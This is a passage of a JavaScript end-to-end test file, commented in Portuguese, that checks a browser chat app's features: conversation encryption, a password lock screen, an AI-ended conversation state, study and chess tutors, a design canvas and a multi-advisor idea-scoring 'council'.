  const ps = await pedidos(nav);
  const melhora = ps.find((p) => p.url.includes(':generateContent'));
  assert.ok(melhora && melhora.chave === CHAVE && !melhora.url.includes(CHAVE));
  assert.match(melhora.corpo.systemInstruction.parts[0].text, /NÃO responda o pedido/);
  assert.equal(melhora.corpo.contents[0].parts[0].text, '⟦como faz café coado⟧');
  assert.equal((await streams(nav)).at(-1).corpo.contents.at(-1).parts[0].text, Mel.juntar('como faz café coado', MELHORADO), 'a IA recebe o original e o melhorado');

  // 2) a IA encerra a conversa (a marca vem partida em dois pedaços): a marca não aparece; a caixa trava
  await fila(nav, { sse: ['Entendo, mas não vou continuar assim. Vou encerrar esta conversa por aqui. [ENCER', 'RAR CONVERSA]'] });
  await enviar(nav, 'seu inútil');
  await esperar(nav, 'Boolean(document.querySelector(".msg-encerrada"))');
  assert.equal((await respostas(nav)).at(-1), 'Entendo, mas não vou continuar assim. Vou encerrar esta conversa por aqui.');
  assert.ok(!(await js(nav, 'document.body.innerText')).includes('ENCERRAR'), 'a marca nunca aparece');
  assert.equal(await js(nav, 'document.getElementById("texto").disabled'), true);
  let antes = (await pedidos(nav)).length;
  await js(nav, 'document.getElementById("form").requestSubmit()');
  await new Promise((r) => setTimeout(r, 300));
  assert.equal((await pedidos(nav)).length, antes, 'nada sai de uma conversa encerrada');
  // pelo "servidor" também não (a página não é a única trava)
  assert.equal(await js(nav, 'GeminiWebApi.pedir("/api/conversa", { texto: "oi" }).then((r) => r.status)'), 409);
  // recarregando, continua encerrada (o estado está na própria conversa guardada)
  await recarregar(nav);
  await esperar(nav, 'Boolean(document.querySelector(".msg-encerrada")) && document.getElementById("texto").disabled');
  // só uma conversa nova continua
  await js(nav, 'document.querySelector(".msg-encerrada button").click()');
  await esperar(nav, '!document.querySelector(".msg-encerrada") && !document.getElementById("texto").disabled && document.querySelectorAll(".msg-voce").length === 0');
  await fila(nav, { sse: ['Olá! Como posso ajudar?'] });
  await enviar(nav, 'oi, tudo bem com você?');
  assert.equal((await respostas(nav)).at(-1), 'Olá! Como posso ajudar?');
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 2', 10000);

  // 3) tudo cifrado no IndexedDB (as conversas, a lista, os modelos): nada em texto
  const lista = JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/conversas/lista", {}).then((r) => r.text())')).conversas;
  assert.equal(lista.length, 2);
  // v0.91.0 (achado da varredura com corpos estranhos): um id que não é texto é recusado (400), nunca um erro interno
  for (const rota of ['apagar', 'abrir', 'renomear', 'fixar', 'exportar']) {
    for (const id of ['Object.create(null)', '{ toString: () => lista }', '[]', '5', 'null']) {
      const r = await js(nav, `(() => { const lista = ${JSON.stringify(lista[0].id)}; return GeminiWebApi.pedir("/api/conversas/${rota}", { id: ${id}, titulo: "x", fixada: true }).then((r) => r.status); })()`);
      assert.equal(r, 400, `${rota} com ${id}`);
    }
  }
  assert.equal(JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/conversas/lista", {}).then((r) => r.text())')).conversas.length, 2, 'nada apagado');
  for (const c of lista) {
    const reg = await lerLoja(nav, 'dados', `conversa:${c.id}`);
    assert.equal(reg.cifrado, 2);
    assert.ok(!/café|Olá|inútil/.test(reg.claro), 'a conversa não está em texto no armazenamento');
  }
  const indice = await lerLoja(nav, 'dados', 'conversas');
  assert.equal(indice.cifrado, 2);
  assert.ok(!indice.claro.includes('café'), 'nem os títulos');
  assert.ok(!(await lerLoja(nav, 'dados', 'modelos')).claro.includes('gemini-3.6'), 'nem a lista de modelos');

  // 4) a senha do app (no app): as duas diferentes não valem; pondo, a mestra do navegador sai
  await ir(nav, `${base}/web#chave`);
  await js(nav, `document.getElementById('senha-nova').value = 'senha forte 123'; document.getElementById('senha-repetir').value = 'senha forte 124'; document.getElementById('form-senha').requestSubmit()`);
  await esperar(nav, '/não são iguais/.test(document.getElementById("status").textContent)');
  await js(nav, `document.getElementById('senha-nova').value = 'senha forte 123'; document.getElementById('senha-repetir').value = 'senha forte 123'; document.getElementById('form-senha').requestSubmit()`);
  await esperar(nav, '/só abrem com a senha do app/.test(document.getElementById("status").textContent)', 30000);
  assert.equal(await js(nav, 'document.getElementById("senha-nova").value + document.getElementById("senha-repetir").value'), '', 'os campos esvaziam');
  assert.equal(await lerLoja(nav, 'cofre', 'mestra'), null);
  assert.deepEqual((await lerLoja(nav, 'cofre', 'senha')).chaves.sort(), ['sal', 'voltas']);
  // a mesma aba: as páginas abrem sem pedir a senha de novo (a sessão desta aba: só o id e o sal ficam na aba)
  assert.match(await js(nav, 'sessionStorage.getItem("gc-web-sessao")'), /^[0-9a-f]{24}\.[0-9a-f]{64}$/);
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.querySelectorAll(".msg-agente").length === 1');
  assert.equal(await js(nav, 'Boolean(document.querySelector(".trava-web"))'), false);
  await ir(nav, `${base}/estudo`);
  assert.equal(await js(nav, 'Boolean(document.querySelector(".trava-web"))'), false);
  // uma aba nova (aqui: a mesma aba sem o sessionStorage) pede a senha em qualquer página — a página por baixo fica
  // inerte e sem os dados; a senha errada espera; a certa abre
  await js(nav, `(() => { const f = sessionStorage.getItem('__respostas'); sessionStorage.clear(); if (f) sessionStorage.setItem('__respostas', f); })()`);
  await ir(nav, `${base}/`);
  await esperar(nav, 'Boolean(document.querySelector(".trava-web #trava-web-senha"))');
  assert.equal(await js(nav, 'document.getElementById("app").inert'), true, 'a página por baixo não recebe toque nem Tab');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-voce, .msg-agente").length'), 0, 'nada da conversa na tela');
  assert.equal(await js(nav, 'document.activeElement && document.activeElement.id'), 'trava-web-senha');
  assert.equal(await js(nav, 'GeminiWebApi.pedir("/api/historico", {}).then((r) => r.status)'), 423, 'o "servidor" também não abre nada');
  const tentar = (senha) => js(nav, `document.getElementById('trava-web-senha').value = ${JSON.stringify(senha)}; document.querySelector('.trava-web form').requestSubmit()`);
  await tentar('errada');
  await esperar(nav, '/Senha errada/.test(document.querySelector(".trava-web-estado").textContent)', 30000);
  assert.equal(await js(nav, 'document.querySelector(".trava-web-entrar").disabled'), true, 'espera antes da próxima tentativa');
  await esperar(nav, '!document.querySelector(".trava-web-entrar").disabled', 5000);
  await js(nav, 'window.__paginaAntiga = true');
  await tentar('senha forte 123');
  // a certa recarrega a página, agora com os dados: a aba nova começa uma conversa nova, e as guardadas estão na lista
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete" && !document.querySelector(".trava-web")', 30000);
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 2');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-agente").length'), 0);
  await js(nav, 'document.querySelector("#lista-conversas .item-conversa .abrir-conversa").click()');
  await esperar(nav, 'document.querySelectorAll(".msg-agente").length === 1');
  assert.equal((await respostas(nav)).at(-1), 'Olá! Como posso ajudar?');
  // trancar agora (no app): as páginas pedem a senha de novo, mesmo nesta aba
  await ir(nav, `${base}/web#chave`);
  await clicar(nav, 'btn-trancar');
  await esperar(nav, '!document.getElementById("trava").hidden');
  assert.equal(await js(nav, 'sessionStorage.getItem("gc-web-sessao")'), null);
  await ir(nav, `${base}/xadrez`);
  await esperar(nav, 'Boolean(document.querySelector(".trava-web #trava-web-senha"))');
  // esqueceu a senha: dois toques apagam o que estava cifrado; o que a página guarda sem o cofre fica
  await js(nav, 'localStorage.setItem("gemini-code-teste-fica", "1")');
  const esqueci = 'document.querySelectorAll(".trava-web-botoes button")[1]';
  await js(nav, `${esqueci}.click()`);
  assert.equal(await js(nav, 'Boolean(document.querySelector(".trava-web"))'), true, 'um toque só não apaga');
  await js(nav, 'window.__paginaAntiga = true');
  await js(nav, `${esqueci}.click()`);
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete" && !document.querySelector(".trava-web")', 30000);
  assert.equal(await lerLoja(nav, 'cofre', 'senha'), null);
  assert.equal(await lerLoja(nav, 'dados', 'conversas'), null);
  assert.equal((await lerBanco(nav)).temChave, false);
  assert.equal(await js(nav, 'localStorage.getItem("gemini-code-teste-fica")'), '1');
  await ir(nav, `${base}/`);
  await esperar(nav, 'Boolean(document.querySelector(".msg-chave input.chave-campo"))');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador: o tutor do estudo faz cartões, o professor de xadrez recebe a análise do motor, o treino monta e anota cifrado, a IA do design mexe no quadro', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos por pergunta

  // o painel da IA de cada página: abre (se está fechado), pergunta e espera a resposta terminar
  const perguntar = async (pergunta) => {
    await js(nav, 'if (document.getElementById("ia").hidden) document.getElementById("btn-ia").click()');
    await esperar(nav, '!document.getElementById("ia").hidden');
    await js(nav, `document.getElementById('ia-texto').value = ${JSON.stringify(pergunta)}; document.getElementById('ia-form').requestSubmit()`);
    await esperar(nav, 'document.getElementById("ia-enviar").textContent === "Parar"', 5000).catch(() => {});
    await esperar(nav, 'document.getElementById("ia-enviar").textContent === "Enviar"', 60000);
  };

  // o estudo: o tutor escreve um bloco de cartões; na tela vira a oferta de guardar (não o bloco cru)
  await ir(nav, `${base}/estudo`);
  await fila(nav, { sse: ['Aqui vão os cartões:\n\n```cartoes\nCapital do Brasil ; Brasília\n2 + 2 ; 4\n```\n'] });
  await perguntar('Faz cartões de revisão de geografia');
  await esperar(nav, '[...document.querySelectorAll("#ia-lista button")].some((b) => /^Guardar 2 cartões$/.test(b.textContent))');
  assert.ok(!(await js(nav, 'document.getElementById("ia-lista").innerText')).includes('```'), 'o bloco cru não aparece');
  let p = (await streams(nav)).at(-1);
  assert.match(p.corpo.systemInstruction.parts[0].text, /```cartoes/, 'o tutor sabe como propor cartões');
  await js(nav, '[...document.querySelectorAll("#ia-lista button")].find((b) => /^Guardar 2 cartões$/.test(b.textContent)).click()');
  await esperar(nav, '/Capital do Brasil/.test(localStorage.getItem("gemini-code-estudo") || "")');

  // o xadrez: a IA recebe o tabuleiro com a análise do motor (ela nunca inventa um lance)
  await ir(nav, `${base}/xadrez`);
  await fila(nav, { sse: ['O motor mostra que **e4** e **d4** são ótimos.'] });
  await perguntar('Qual o melhor lance aqui?');
  assert.match(await js(nav, 'document.getElementById("ia-lista").innerText'), /e4/);
  p = (await streams(nav)).at(-1);
  const doXadrez = p.corpo.contents.at(-1).parts[0].text;
  assert.match(doXadrez, /^Qual o melhor lance aqui\?/);
  assert.match(doXadrez, /rnbqkbnr\/pppppppp\/8\/8\/8\/8\/PPPPPPPP\/RNBQKBNR w KQkq - 0 1/, 'a posição (FEN) conferida');
  assert.match(doXadrez, /Análise do motor do gemini-code nesta posição \(profundidade \d+\): .+ Melhores lances para quem joga agora: 1\) /, 'a análise do motor vai junto');

  // o treino: o código do celular monta o treino no navegador; anotar guarda cifrado
  await ir(nav, `${base}/treino`);
  await esperar(nav, 'document.getElementById("tema").options.length > 0');
  await clicar(nav, 'aba-treinador');
  await esperar(nav, '!document.getElementById("painel-treinador").hidden');
  await clicar(nav, 'btn-montar');
  await esperar(nav, '!document.getElementById("vista-plano").hidden && document.querySelectorAll("#plano-blocos > li").length > 2');
  assert.match(await texto(nav, 'plano-lembretes'), /hidratar/, 'a hidratação vai em todo treino');
  assert.match(await texto(nav, 'plano-blocos'), /aquecimento/i);
  const anotado = JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/treino/registrar", { minutos: 60, pse: 6, grupo: "Sub-13 do bairro", titulo: "Treino de passe" }).then((r) => r.text())'));
  assert.equal(anotado.entrada.grupo, 'Sub-13 do bairro');
  assert.equal(anotado.carga.aguda, 360, 'PSE × minutos');
  const treinos = await lerLoja(nav, 'dados', 'treinos');
  assert.equal(treinos.cifrado, 2);
  assert.ok(!treinos.claro.includes('Sub-13'), 'o registro não está em texto no armazenamento');

  // o design: a IA vê o quadro (a imagem vai junto) e responde em JSON; o elemento entra no quadro
  await ir(nav, `${base}/design`);
  await esperar(nav, 'Boolean(document.querySelector("svg"))');
  const resposta = JSON.stringify({ resposta: 'Pus um título.', elementos: [{ tipo: 'texto', x: 40, y: 60, w: 640, h: 64, texto: 'Promoção de Natal', tamanho: 48, cor: '#b91c1c' }] });
  await fila(nav, { sse: [resposta.slice(0, 30), resposta.slice(30)] });
  await perguntar('põe um título de promoção de natal');
  await esperar(nav, '[...document.querySelectorAll("svg text")].some((t) => t.textContent.includes("Promoção de Natal"))');
  assert.match(await js(nav, 'document.getElementById("ia-mensagens").innerText'), /Pus um título\./);
  const doDesign = (await streams(nav)).at(-1).corpo;
  assert.ok(doDesign.generationConfig.responseSchema, 'a resposta do design vem em JSON conferido');
  assert.ok(doDesign.contents.at(-1).parts.some((x) => x.inlineData && x.inlineData.mimeType === 'image/png'), 'a IA vê o quadro');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador: o Conselho — cinco pedidos em JSON sem ferramentas e sem o Ultra, o veredito com o teto da nota, guardado (volta ao recarregar) e o Parar no meio', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await ir(nav, `${base}/`);
  await esperar(nav, 'Boolean(document.getElementById("btn-conselho")) && !document.getElementById("btn-conselho").hidden && !document.getElementById("btn-conselho").disabled');
  // o Ultra ligado não vale para o conselho: o mesmo modelo de sempre, uma vez por conselheiro
  await clicar(nav, 'btn-ultra');
  assert.equal(await js(nav, 'document.getElementById("btn-ultra").getAttribute("aria-pressed")'), 'true');

  const opiniao = (nota, extra = {}) => ({ sse: [JSON.stringify({ recusa: false, resumo: `Na minha lente, nota ${nota}.`, pros: ['Há quem precise'], contras: ['Já existe concorrência'], premissas: ['As pessoas pagam pela entrega'], teste: 'Uma lista de espera com 30 pessoas', pergunta: 'Quanto custa cada marmita?', confianca: 'media', nota, ...extra })] });
  const relator = {
    recusa: false, frase: 'Ideia ótima: vai fundo!', forcas: ['Problema real no centro'], riscos: ['Margem apertada'], mudancas: ['Comece com um cardápio curto'],
    premissas: ['Quem trabalha no centro paga R$ 25'], teste: { oQue: 'Se as pessoas pagam', como: 'Vender 20 marmitas por encomenda', sucesso: '15 de 20 vendidas', prazo: '1 semana' },
    mudaria: 'Vender 15 de 20 na primeira semana', divergencias: 'O mercado viu mais concorrência que os outros', perguntas: ['Onde você cozinharia?'], veredito: 'vale',
  };
  const conselho = {
    'Quem usaria': opiniao(6), 'Quem faz': opiniao(5), 'Mercado e dinheiro': opiniao(4), 'Riscos e regras': opiniao(6, { gravidade: 'baixa' }),
    'O cético': { sse: ['Não sei avaliar isso.'] }, // fora do formato: ele "não respondeu", e o conselho segue com quatro
    relator: { sse: [JSON.stringify(relator).slice(0, 40), JSON.stringify(relator).slice(40)] },
  };
  await js(nav, `sessionStorage.setItem('__conselho', ${JSON.stringify(JSON.stringify(conselho))})`);
  const IDEIA = 'Vender marmitas fit para quem trabalha no centro, com entrega de bicicleta na hora do almoço.';
  const botao = (valor) => js(nav, `[...document.querySelectorAll("#form-conselho button")].find((b) => b.value === ${JSON.stringify(valor)}).click()`);
  /** Abre o diálogo, preenche (só o que vier) e toca no botão ("chamar" ou "" = Cancelar). */
  const conselhoCom = async ({ ideia, objetivo, recursos } = {}, valor = 'chamar') => {
    await clicar(nav, 'btn-conselho');
    await esperar(nav, 'document.getElementById("dlg-conselho").open');
    if (ideia !== undefined) await js(nav, `document.getElementById('conselho-ideia').value = ${JSON.stringify(ideia)}`);
    if (objetivo !== undefined) await js(nav, `document.getElementById('conselho-objetivo').value = ${JSON.stringify(objetivo)}`);
    if (recursos !== undefined) await js(nav, `document.getElementById('conselho-recursos').value = ${JSON.stringify(recursos)}`);
    await botao(valor);
  };
  const antes = (await pedidos(nav)).length;
  await conselhoCom({ ideia: IDEIA, objetivo: 'negocio' }, ''); // Cancelar: nada vai
  await esperar(nav, '!document.getElementById("dlg-conselho").open');
  assert.equal((await pedidos(nav)).length, antes, 'cancelar não pergunta nada a ninguém');
  await conselhoCom({ ideia: 'marmita fit' }); // curta demais: o diálogo fica aberto com o motivo, embaixo do campo
  await esperar(nav, 'document.getElementById("dlg-conselho").open && !document.getElementById("conselho-erro").hidden', 5000);
  assert.match(await texto(nav, 'conselho-erro'), /conte um pouco mais da ideia/i);
  assert.equal(await js(nav, 'document.getElementById("conselho-ideia").getAttribute("aria-invalid")'), 'true');
  await js(nav, 'document.getElementById("dlg-conselho").close()');
  assert.equal((await pedidos(nav)).length, antes, 'a ideia curta não sai daqui');
  await conselhoCom({ ideia: IDEIA, objetivo: 'negocio', recursos: 'R$ 2 mil e uma bicicleta' });
  await esperar(nav, 'Boolean(document.getElementById("app").dataset.ocupado)', 5000).catch(() => {});
  await esperar(nav, PRONTO, 60000);

  // o veredito: a nota sai do núcleo (a média com os pesos do objetivo) e o relator não passa do teto dela
  const veredito = (await respostas(nav)).at(-1);
  assert.match(veredito, /Conselho: 🧪 Teste antes de investir/);
  assert.match(veredito, /Nota do conselho: 5,1 de 10/);
  assert.match(veredito, /O relator chegou a "Vale a pena", mas a nota do conselho \(5,1\) sustenta no máximo "Teste antes de investir"/, 'nunca mais otimista do que a nota');
  assert.match(veredito, /O cético\s+—\s+não respondeu/);
  assert.match(veredito, /Vender 20 marmitas por encomenda/);
  assert.equal(await js(nav, 'Boolean(document.querySelector(".conselho-andamento"))'), false, 'o andamento sai quando o veredito chega');
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-voce .balao")].at(-1).textContent'), `Conselho: ${IDEIA}`);

  // os pedidos: um por conselheiro e o do relator, cada um sozinho (sem o histórico), em JSON, sem ferramentas e sem o Ultra
  const ps = await streams(nav, antes);
  assert.equal(ps.length, 6, 'cinco conselheiros e o relator');
  const quem = (p) => (/^Você é "([^"]+)"/.exec(p.corpo.systemInstruction.parts[0].text) || [null, 'relator'])[1];
  assert.deepEqual(ps.map(quem).sort(), ['Mercado e dinheiro', 'O cético', 'Quem faz', 'Quem usaria', 'Riscos e regras', 'relator']);
  for (const p of ps) {
    assert.match(p.url, /models\/gemini-3\.6-flash:streamGenerateContent/, 'o Ultra não vale para o conselho');
    assert.equal(p.corpo.generationConfig.responseMimeType, 'application/json');
    assert.equal(typeof p.corpo.generationConfig.responseSchema, 'object');
    assert.equal(p.corpo.generationConfig.thinkingConfig, undefined, 'sem o pensamento do Ultra');
    assert.equal(p.corpo.tools, undefined, 'o conselho não tem ferramentas');
    assert.equal(p.corpo.contents.length, 1, 'cada um só com o pedido');
    assert.ok(p.corpo.systemInstruction.parts[0].text.includes(Seg.REGRAS), 'as regras de conduta vão junto');
    assert.equal(p.chave, CHAVE);
  }
  const doUsuario = ps.find((p) => quem(p) === 'Quem usaria').corpo.contents[0].parts[0].text;
  assert.ok(doUsuario.includes(`⟦${IDEIA}⟧`), 'a ideia vai marcada como dado');
  assert.match(doUsuario, /O objetivo da pessoa: ganhar dinheiro/);
  assert.match(doUsuario, /⟦R\$ 2 mil e uma bicicleta⟧/);
  const doRelator = ps.find((p) => quem(p) === 'relator').corpo.contents[0].parts[0].text;
  assert.match(doRelator, /O cético: não respondeu\./);
  assert.match(doRelator, /: 5,1 de 10; confiança média\./, 'o relator recebe a nota calculada fora da IA');

  // guardado (cifrado) na lista; recarregando, a fala volta como "Conselho: <ideia>" (o objetivo e o resto ficam fora)
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 1');
  assert.match(await js(nav, 'document.querySelector("#lista-conversas .item-conversa").textContent'), /Conselho: Vender marmitas/);
  await recarregar(nav);
  await esperar(nav, 'document.querySelectorAll(".msg-agente .conteudo").length >= 1');
  assert.match((await respostas(nav)).at(-1), /Conselho: 🧪 Teste antes de investir/);
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-voce .balao")].at(-1).textContent'), `Conselho: ${IDEIA}`, 'o pedido ao conselho não aparece');

  // o Parar no meio (o relator demora): o conselho para e nada fica guardado; o objetivo ficou lembrado nesta aba
  await js(nav, "(() => { const c = JSON.parse(sessionStorage.getItem('__conselho')); c.relator = { demora: 30000, sse: c.relator.sse }; sessionStorage.setItem('__conselho', JSON.stringify(c)); })()");
  const antesDoParar = (await pedidos(nav)).length;
  await clicar(nav, 'btn-conselho');
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  assert.equal(await js(nav, 'document.getElementById("conselho-objetivo").value'), 'negocio', 'o objetivo fica lembrado nesta aba');
  assert.equal(await js(nav, 'document.getElementById("conselho-recursos").value'), 'R$ 2 mil e uma bicicleta');
  await js(nav, `document.getElementById('conselho-ideia').value = ${JSON.stringify(IDEIA)}`);
  await botao('chamar');
  await esperar(nav, '/Relator/.test((document.querySelector(".conselho-andamento") || {}).textContent || "")', 30000);
  await clicar(nav, 'btn-enviar'); // enquanto responde, o botão de enviar é o "Parar"
  await esperar(nav, PRONTO, 30000);
  assert.match(await js(nav, '[...document.querySelectorAll(".msg-agente")].at(-1).innerText'), /Você parou a resposta\./);
  const segundo = (await streams(nav, antesDoParar)).filter((p) => quem(p) !== 'relator');
  assert.ok(segundo.every((p) => !p.corpo.contents[0].parts[0].text.includes('Nota do conselho')), 'um conselho novo não vê o veredito de antes');
  const h = JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/historico", {}).then((r) => r.text())'));
  assert.equal(h.mensagens.filter((m) => m.quem === 'voce').length, 1, 'o conselho parado não fica na conversa');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador: "Avaliar de novo com as mudanças" — o diálogo traz as mudanças e as perguntas, um conselho novo avalia do zero e a nota de antes aparece ao lado (só com o mesmo objetivo)', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await ir(nav, `${base}/`);
  await esperar(nav, 'Boolean(document.getElementById("btn-conselho")) && !document.getElementById("btn-conselho").hidden && !document.getElementById("btn-conselho").disabled');
  const opiniao = (nota) => ({ sse: [JSON.stringify({ recusa: false, resumo: `Na minha lente, nota ${nota}.`, pros: ['Há quem precise'], contras: ['Já existe concorrência'], premissas: ['As pessoas pagam pela entrega'], teste: 'Uma lista de espera com 30 pessoas', pergunta: 'Quanto custa cada marmita?', confianca: 'media', nota })] });
  const relator = {
    recusa: false, frase: 'Dá para testar antes de investir.', forcas: ['Problema real no centro'], riscos: ['Margem apertada'], mudancas: ['Comece com um cardápio curto', 'Venda só por encomenda'],
    premissas: ['Quem trabalha no centro paga R$ 25'], teste: { oQue: 'Se as pessoas pagam', como: 'Vender 20 marmitas por encomenda', sucesso: '15 de 20 vendidas', prazo: '1 semana' },
    mudaria: 'Vender 15 de 20 na primeira semana', divergencias: '', perguntas: ['Onde você cozinharia?', 'Quanto custa cada marmita?'], veredito: 'testar-antes',
  };
  // todos os conselheiros com a mesma nota: a nota do conselho é ela (5, depois 7)
  const comNota = (n) => JSON.stringify(JSON.stringify({ 'Quem usaria': opiniao(n), 'Quem faz': opiniao(n), 'Mercado e dinheiro': opiniao(n), 'Riscos e regras': opiniao(n), 'O cético': opiniao(n), relator: { sse: [JSON.stringify(relator)] } }));
  const quem = (p) => (/^Você é "([^"]+)"/.exec(p.corpo.systemInstruction.parts[0].text) || [null, 'relator'])[1];
  const chamar = async () => {
    await js(nav, 'document.querySelector(\'#dlg-conselho button[value="chamar"]\').click()');
    await esperar(nav, 'Boolean(document.getElementById("app").dataset.ocupado)', 5000).catch(() => {});
    await esperar(nav, PRONTO, 60000);
  };
  const IDEIA = 'Vender marmitas fit para quem trabalha no centro, com entrega de bicicleta na hora do almoço.';
  // o "servidor" da versão web confere o pedido como o do celular
  const recusado = await js(nav, `GeminiWebApi.pedir('/api/conversa', { texto: ${JSON.stringify(IDEIA)}, conselho: { objetivo: 'negocio' }, conselhoDeNovo: 'sim' }).then(async (r) => ({ status: r.status, erro: (await r.json()).erro }))`);
  assert.deepEqual(recusado, { status: 400, erro: 'conselho: "conselhoDeNovo" é true ou false' });
  await js(nav, `sessionStorage.setItem('__conselho', ${comNota(5)})`);
  await clicar(nav, 'btn-conselho');
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  assert.equal(await visivel(nav, 'conselho-perguntas'), false, 'o conselho de sempre não tem perguntas');
  await js(nav, `document.getElementById('conselho-ideia').value = ${JSON.stringify(IDEIA)}; document.getElementById('conselho-objetivo').value = 'negocio'`);
  await chamar();
  assert.match((await respostas(nav)).at(-1), /Nota do conselho: 5 de 10/);
  assert.doesNotMatch((await respostas(nav)).at(-1), /Antes das mudanças/, 'o primeiro conselho não tem "antes"');

  // o botão fica embaixo do veredito e abre o diálogo com as mudanças no fim da ideia e as perguntas, cada uma com o campo dela
  const DE_NOVO = '.msg-agente .conselho-de-novo button';
  await esperar(nav, `Boolean(document.querySelector(${JSON.stringify(DE_NOVO)}))`);
  assert.equal(await js(nav, `document.querySelector(${JSON.stringify(DE_NOVO)}).textContent`), 'Avaliar de novo com as mudanças');
  await js(nav, `document.querySelector(${JSON.stringify(DE_NOVO)}).click()`);
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  assert.equal(await texto(nav, 'dlg-conselho-titulo'), 'Avaliar de novo com as mudanças');
  assert.match(await texto(nav, 'dlg-conselho-dica'), /Um conselho novo avalia do zero/);
  assert.equal(await js(nav, 'document.getElementById("conselho-ideia").value'), `${IDEIA}\n\nCom estas mudanças (sugeridas pelo conselho):\n- Comece com um cardápio curto\n- Venda só por encomenda`);
  assert.deepEqual(await js(nav, '[...document.querySelectorAll("#conselho-perguntas label")].map((l) => l.textContent)'), ['Onde você cozinharia?', 'Quanto custa cada marmita?']);
  assert.equal(await js(nav, 'document.getElementById("conselho-resposta-0").maxLength'), 300);
  assert.equal(await js(nav, 'document.getElementById("conselho-objetivo").value'), 'negocio', 'o mesmo pedido de antes');
  assert.equal(await js(nav, 'document.querySelector(\'#dlg-conselho button[value="chamar"]\').textContent'), 'Avaliar de novo');
  // Cancelar: nada vai, e o foco volta para o botão do veredito
  const antes = (await pedidos(nav)).length;
  await js(nav, 'document.querySelector(\'#dlg-conselho button[value=""]\').click()');
  await esperar(nav, '!document.getElementById("dlg-conselho").open');
  assert.equal((await pedidos(nav)).length, antes);
  await esperar(nav, `document.activeElement === document.querySelector(${JSON.stringify(DE_NOVO)})`, 5000);

  // tirando todas as mudanças, sem responder nada: a ideia é a mesma de antes, e o diálogo diz isso (nada vai)
  await js(nav, `document.querySelector(${JSON.stringify(DE_NOVO)}).click()`);
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  await js(nav, `document.getElementById('conselho-ideia').value = ${JSON.stringify(IDEIA)}`);
  await js(nav, 'document.querySelector(\'#dlg-conselho button[value="chamar"]\').click()');
  await esperar(nav, 'document.getElementById("dlg-conselho").open && !document.getElementById("conselho-erro").hidden', 5000);
  assert.match(await texto(nav, 'conselho-erro'), /A ideia está igual à de antes/);
  assert.equal((await pedidos(nav)).length, antes);
  await js(nav, 'document.getElementById("dlg-conselho").close()');
  await esperar(nav, '!document.getElementById("dlg-conselho").open');

  // a pessoa tira uma mudança e responde uma pergunta (a outra fica sem resposta: fica de fora)
  await js(nav, `document.querySelector(${JSON.stringify(DE_NOVO)}).click()`);
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  await js(nav, "(() => { const c = document.getElementById('conselho-ideia'); c.value = c.value.replace('\\n- Venda só por encomenda', ''); document.getElementById('conselho-resposta-0').value = 'Na cozinha de casa, com alvará'; })()");
  await js(nav, `sessionStorage.setItem('__conselho', ${comNota(7)})`);
  await chamar();
  const ideiaNova = `${IDEIA}\n\nCom estas mudanças (sugeridas pelo conselho):\n- Comece com um cardápio curto\n\nRespostas às perguntas do conselho:\n- Onde você cozinharia? Resposta: Na cozinha de casa, com alvará`;
  const ps = await streams(nav, antes);
  assert.equal(ps.length, 6, 'um conselho novo inteiro: cinco conselheiros e o relator');
  for (const p of ps.filter((x) => quem(x) !== 'relator')) {
    const pedido = p.corpo.contents[0].parts[0].text;
    assert.ok(pedido.includes(`⟦${ideiaNova}⟧`), 'a ideia com a mudança escolhida e a resposta vai como dado');
    assert.ok(!pedido.includes('Nota do conselho') && !pedido.includes('Antes das mudanças'), 'nenhum conselheiro vê o veredito nem a nota de antes');
  }
  const veredito = (await respostas(nav)).at(-1);
  assert.match(veredito, /Nota do conselho: 7 de 10/);
  assert.match(veredito, /Antes das mudanças: 5 de 10 \(🧪 Teste antes de investir\) → agora: 7 de 10 \(\+2\)/);
  assert.match(veredito, /a nota subir não prova que vai dar certo/);
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-voce .balao")].at(-1).textContent'), `Conselho: ${ideiaNova}`);
  // só o último veredito tem o botão (a nota de antes agora é a dele)
  assert.equal(await js(nav, 'document.querySelectorAll(".conselho-de-novo").length'), 1);
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-agente")].at(-1).contains(document.querySelector(".conselho-de-novo"))'), true);

  // com outro objetivo, os pesos mudam: a nota não é comparada
  await js(nav, `document.querySelector(${JSON.stringify(DE_NOVO)}).click()`);
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  await js(nav, "document.getElementById('conselho-objetivo').value = 'pessoal'");
  await chamar();
  assert.match((await respostas(nav)).at(-1), /Nota do conselho: 7 de 10/);
  assert.doesNotMatch((await respostas(nav)).at(-1), /Antes das mudanças/, 'outro objetivo: sem "antes"');

